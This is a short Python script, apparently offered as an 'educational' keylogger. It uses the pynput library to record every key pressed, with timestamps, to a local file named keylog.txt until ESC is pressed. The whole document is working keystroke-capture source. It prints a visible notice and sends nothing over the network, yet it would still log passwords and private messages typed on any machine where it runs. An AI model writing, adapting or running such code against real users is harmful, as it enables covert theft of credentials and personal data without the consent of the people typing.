from pynput import keyboard
from datetime import datetime

log_file = "keylog.txt"

print("⚠️ Educational Keylogger Running...")
print("Press ESC to stop.")
print("For cybersecurity awareness purposes only.\n")

def write_log(data):
    with open(log_file, "a") as f:
        f.write(data)

def on_press(key):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    try:
        log_entry = f"[{timestamp}] KEY: {key.char}\n"
    except AttributeError:
        log_entry = f"[{timestamp}] SPECIAL KEY: {key}\n"

    write_log(log_entry)

def on_release(key):
    if key == keyboard.Key.esc:
        print("\n🛑 Keylogger stopped safely.")
        return False

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()